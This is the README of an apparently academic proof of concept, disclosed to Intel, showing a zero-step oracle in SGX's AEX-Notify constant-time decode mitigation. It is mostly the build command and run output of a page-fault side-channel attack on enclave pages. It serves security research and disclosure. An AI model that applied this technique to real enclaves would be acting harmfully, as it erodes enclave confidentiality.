# CTD zero-step oracle PoC

§3.1 and §5.1. Shows that the Stage-I CTD dereferences `SSA[0].RIP` even after
an interrupt in the mitigation, so the accessed code page tells a zero-step
apart from a single-step. AEXs are triggered with page faults instead of
timer interrupts. See `ISSUE.md` for the write-up sent to Intel.

Needs the SDK with `0001-reconfigure-AEP-TCS-ebase.patch` (`sdk/intel-sdk`)
and does not include the CTD fix.

Example output:

```
$ SGX_STEP=1 make clean all && ./app > README.md
[===] Enclave [===]
[RM] encl.o asm.o encl.unsigned.so encl.so libencl_proxy.a
[RM] encl_t.o encl_u.o encl_t.h encl_t.c encl_u.h encl_u.c
[RM] main.o app
[===] Enclave [===]
[GEN] sgx_edger8r encl.edl
[CC]  encl_t.c (trusted edge)
[CC]  encl.c (core)
[AS]  asm.S (core)
[LD]   encl.o asm.o encl_t.o -lsgx_trts encl.unsigned.so
[SGN] encl.unsigned.so
[CC]  encl_u.c (untrusted edge)
[AR]   libencl_proxy.a
[CC]  main.c
[LD] main.o -o app
== creating enclave ==
enclave base at 0x7fcc30c00000
target data page at 0x7fcc30c19800; code page at 0x7fcc30c03000; ctd at 0x7fcc30c04340

== dry run to allocate pages ==

== demonstrating zero-step oracle ==
    L mprotect: revoking access to page 0x7fcc30c19000..
entering ecall_access_target_loc
  +++ AEX: @0x03000 simulating zero-step (next AEX in atomic mitigation stub)
  +++ AEX: @0x1284e re-entering zero-stepped enclave via AEX-Notify handler
    L mprotect: revoking access to page 0x7fcc30c04000..
  +++ AEX: @0x04340 page-fault state machine: entering ct_decode
    L mprotect: restoring access to page 0x7fcc30c04000..
    L mprotect: revoking access to page 0x7fcc30c05000..
    L mprotect: revoking access to page 0x7fcc30c03000..
  +++ AEX: @0x04ffd page-fault state machine: inside ct_decode
        L this was a zero-step: secret-dependent CTD *RIP access did not fault
    L mprotect: restoring access to page 0x7fcc30c05000..
    L mprotect: restoring access to page 0x7fcc30c19000..
    L mprotect: restoring access to page 0x7fcc30c03000..

== demonstrating single-step oracle ==
    L mprotect: revoking access to page 0x7fcc30c19000..
entering ecall_access_target_loc
  +++ AEX: @0x03000 simulating single-step (next AEX in enclave application)
    L mprotect: restoring access to page 0x7fcc30c19000..
  +++ AEX: @0x0300a re-entering single-stepped enclave via AEX-Notify handler
    L mprotect: revoking access to page 0x7fcc30c04000..
  +++ AEX: @0x04340 page-fault state machine: entering ct_decode
    L mprotect: restoring access to page 0x7fcc30c04000..
    L mprotect: revoking access to page 0x7fcc30c05000..
    L mprotect: revoking access to page 0x7fcc30c03000..
  +++ AEX: @0x04520 page-fault state machine: inside ct_decode
        L this was a single-step: secret-dependent CTD *RIP access faulted
    L mprotect: restoring access to page 0x7fcc30c05000..
    L mprotect: restoring access to page 0x7fcc30c19000..
    L mprotect: restoring access to page 0x7fcc30c03000..
all is well; exiting..
```
